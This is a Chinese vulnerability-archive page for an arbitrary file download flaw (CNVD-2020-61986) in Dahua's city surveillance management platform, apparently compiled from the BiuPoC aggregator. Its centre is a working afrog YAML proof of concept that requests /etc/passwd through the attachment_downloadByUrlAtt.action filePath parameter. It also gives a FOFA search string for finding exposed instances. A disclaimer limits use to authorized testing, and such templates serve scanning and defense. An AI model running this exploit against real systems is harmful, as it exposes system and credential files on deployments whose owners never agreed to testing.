---
title: 'dahua-dss-file-read: 大华 城市安防监控系统平台管理 attachment_downloadByUrlAtt.action 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华城市安防监控系统平台管理
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-dss-file-read.yaml
biupoc_url: https://poc.biu.life/ti/v3PeglWkLiZui0GNPfElO-uocw6NDFkmHKrVTb0q8dR-TP9WFAI-nAicZVVgtuJsKa3GmJoMisE0mTiSQbOZvle3PnjQWclD38v5SObIvgl_Fpgpq7Cs7ZeMfY9Fwv4M8V1vBA59jXzLG6kAfvzN5a79rSQJQdE0iXq9eOHIW1-VgkThAsHbnYj4WfSjBRWK1iGLCj-SOw
references:
- https://www.cnblogs.com/pursue-security/p/17738749.html
- https://peiqi.wgpsec.org/wiki/iot/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%20%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E7%B3%BB%E7%BB%9F%E5%B9%B3%E5%8F%B0%E7%AE%A1%E7%90%86%20attachment_downloadByUrlAtt.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EDSS%E6%95%B0%E5%AD%97%E7%9B%91%E6%8E%A7%E7%B3%BB%E7%BB%9Fattachment_downloadAtt.action%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/KKleeeaa/article/details/135980655
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-61986
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E5%A4%A7%E5%8D%8E%20%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E7%B3%BB%E7%BB%9F%E5%B9%B3%E5%8F%B0%E7%AE%A1%E7%90%86%20attachment_downloadByUrlAtt.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2008271.html
- https://www.cnblogs.com/icssec/articles/18001716
- https://cn-sec.com/archives/2551372.html
- https://cn-sec.com/archives/2464333.html
- https://github.com/emadshanab/goby-poc/blob/main/Dahua-DSS-System-Arbitrary-file-download-CNVD-2020-61986.json
---

# dahua-dss-file-read: 大华 城市安防监控系统平台管理 attachment_downloadByUrlAtt.action 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v3PeglWkLiZui0GNPfElO-uocw6NDFkmHKrVTb0q8dR-TP9WFAI-nAicZVVgtuJsKa3GmJoMisE0mTiSQbOZvle3PnjQWclD38v5SObIvgl_Fpgpq7Cs7ZeMfY9Fwv4M8V1vBA59jXzLG6kAfvzN5a79rSQJQdE0iXq9eOHIW1-VgkThAsHbnYj4WfSjBRWK1iGLCj-SOw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华城市安防监控系统平台管理
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华城市安防监控系统平台管理存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器上的任意文件fofa: app="dahua-DSS"

## PoC

```yaml
id: dahua-dss-file-read

info:
  name: "大华 城市安防监控系统平台管理 attachment_downloadByUrlAtt.action 任意文件下载漏洞"
  author: zan8in
  severity: high
  verified: true
  description: |-
    大华城市安防监控系统平台管理存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器上的任意文件
    fofa: app="dahua-DSS"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%20%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E7%B3%BB%E7%BB%9F%E5%B9%B3%E5%8F%B0%E7%AE%A1%E7%90%86%20attachment_downloadByUrlAtt.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
  tags: dahua,dss,file-read
  created: 2024/04/04

rules:
  r0:
    request:
      method: GET
      path: "/portal/attachment_downloadByUrlAtt.action?filePath=file:///etc/passwd"
    expression: |
      response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-dss-file-read-大华-城市安防监控系统平台管理-attachment-downloadbyurlatt-action-任意文件下载漏洞.yaml`](../../pocs/2025/2025_dahua-dss-file-read-大华-城市安防监控系统平台管理-attachment-downloadbyurlatt-action-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-dss-file-read.yaml
- https://www.cnblogs.com/pursue-security/p/17738749.html
- https://peiqi.wgpsec.org/wiki/iot/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%20%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E7%B3%BB%E7%BB%9F%E5%B9%B3%E5%8F%B0%E7%AE%A1%E7%90%86%20attachment_downloadByUrlAtt.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EDSS%E6%95%B0%E5%AD%97%E7%9B%91%E6%8E%A7%E7%B3%BB%E7%BB%9Fattachment_downloadAtt.action%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/KKleeeaa/article/details/135980655
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-61986
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E5%A4%A7%E5%8D%8E%20%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E7%B3%BB%E7%BB%9F%E5%B9%B3%E5%8F%B0%E7%AE%A1%E7%90%86%20attachment_downloadByUrlAtt.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2008271.html
- https://www.cnblogs.com/icssec/articles/18001716
- https://cn-sec.com/archives/2551372.html
- https://cn-sec.com/archives/2464333.html
- https://github.com/emadshanab/goby-poc/blob/main/Dahua-DSS-System-Arbitrary-file-download-CNVD-2020-61986.json
